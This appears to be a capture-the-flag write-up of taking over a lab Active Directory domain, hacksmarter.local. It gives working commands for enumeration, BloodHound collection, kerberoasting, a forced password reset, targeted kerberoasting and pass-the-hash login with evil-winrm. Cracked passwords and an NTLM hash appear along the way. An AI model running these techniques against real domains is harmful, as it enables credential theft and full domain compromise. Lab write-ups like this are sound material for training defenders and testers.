## Enumeration

```bash 
nmap -sC -sV -A 10.1.248.7 -T4 
```

```bash
xypher@kali:~$ nmap -sC -sV -A 10.1.248.7 -T4 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-15 07:08 -0500
Nmap scan report for DC01.hacksmarter.local (10.1.248.7)
Host is up (0.27s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-15 12:09:02Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
|_ssl-date: TLS randomness does not represent time
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
|_ssl-date: TLS randomness does not represent time
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2026-12-10T15:48:06
|_Not valid after:  2027-12-10T15:48:06
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   DNS_Tree_Name: hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-15T12:10:02+00:00
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Not valid before: 2026-12-09T15:57:15
|_Not valid after:  2027-06-10T15:57:15
|_ssl-date: 2026-12-15T12:10:21+00:00; 0s from scanner time.
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-15T12:10:04
|_  start_date: N/A

TRACEROUTE (using port 53/tcp)
HOP RTT       ADDRESS
1   272.46 ms 10.200.0.1
2   ...
3   274.08 ms DC01.hacksmarter.local (10.1.248.7)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 103.28 seconds
```


```bash
nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123' --shares 
```

![[Pasted image 20261210225646.png]]


```bash
nxc smb hacksmarter.local -u 'faraday' -p 'hacksmarter123' --users
```

![[Pasted image 20261212223736.png]]

This will pull up the domain names for each ip so u can put them to host file'

```bash
nxc smb 10.10.10.10 -u 'faraday' -p 'hacksmarter123' --generate-hosts-file host.txt
```

## Collecting bloodhound loot 

```bash
nxc ldap 10.10.10.10 -u 'faraday' -p 'hacksmarter' --bloodhound --collection All --dns-server 10.10.10.10 
```

give the blood hound data querying the AD ( nxc doesn't works so i switched to bloodhound-python)

```bash
bloodhound-python -d hacksmarter.local -u 'faraday' -p 'hacksmarter123' -ns 10.1.248.7 -c All --zip
```

## Blood hound Analysis

In blood hound use the all domains in cypher queries  to see who are the admins

**High privilege domains** admins

![[Pasted image 20261213132254.png]]


**Kerberoastable users** 

![[Pasted image 20261213132720.png]]

### **Accessing** **ALT.SVC**

**kerberoasting**

```bash
nxc smb 10.10.10.10 -u 'faraday' -p 'hacksmarter' --kerberoasting output.txt
```

![[Pasted image 20261215154536.png]]

IF nxc doesn't work use impacket-GetusersSPNs  

```bash
impacket-GetusersSPNs 'hacksmarter.local'/'faraday':'hacksmarter123' -dc-ip 10.10.10.10 -request
```

**Cracking the hash**

```bash
alt.svc:babygirl1
```

![[Pasted image 20261215161353.png|521]]

![[Pasted image 20261215162333.png]]

Enumerating shared folders and there access permission

![[Pasted image 20261215163353.png]]

Out-bound object controls of ALT.SVC blood-hound graph

![[Pasted image 20261215172417.png]]

**YORINOBU Compromised** using generic all access 

```bash
bloodyad -u 'alt.svc' -p 'babygirl1' -d hacksmarter.local -i 10.1.248.7 set password 'YORINOBU' 'pwned123!'

[+] Password changed successfully!

```

```bash
Username = YORINOBU
Password = pwned123!
```

![[Pasted image 20261215173702.png]]

**Members of YORINOBU**

![[Pasted image 20261215190856.png]]

Since YORINOBU has RD we will try evil-rm to connect to that 

```bash
evil-winrm -i 10.1.248.7 -u 'YORINOBU' -p 'pwned123!'
```

![[Pasted image 20261215191334.png]]

Admin access blocked 

![[Pasted image 20261215200042.png]]

Since we have generic write access to SOULKILLER.SVC we can do targeted kerberoasting 

![[Pasted image 20261215200649.png]]

```bash
nxc ldap hacksmarter.local -u 'YORINOBU' -p 'pwned123!' --kerberoasting TKoutput.txt --targeted-kerberoast "SOULKILLER.SVC"
```

Obtained the hash of SOULKILLER.SVC

![[Pasted image 20261215201744.png]]

Cracking the HASH with HASHCAT

![[Pasted image 20261215202659.png]]

![[Pasted image 20261215202752.png]]

shares of SOULKILLER.SVC

![[Pasted image 20261215203014.png]]

**SOULKILLER.SVC Compromised** 

```bash
username = SOULKILLER.SVC
Password = MYpassword123#
```

Outbound object controls of SOULKILLER.SVC

![[Pasted image 20261215215945.png|561]]

ADCS

![[Pasted image 20261215231349.png|660]]
![[Pasted image 20261215231457.png|662]]

I used Netexec but it doesn't worked for me so i used Certipy-ad

![[Pasted image 20261215232820.png]]

auth Certipy

![[Pasted image 20261215233354.png]]


Full domain compromised 

access to the flag 

```bash
evil-winrm -u 'the_emperor' -H 'd87640b0d83dc7f90f5f30bd6789b133' -i dc01.hacksmarter.local
```

![[Pasted image 20261215234149.png]]

![[Pasted image 20261215234501.png]]

# Machine done 

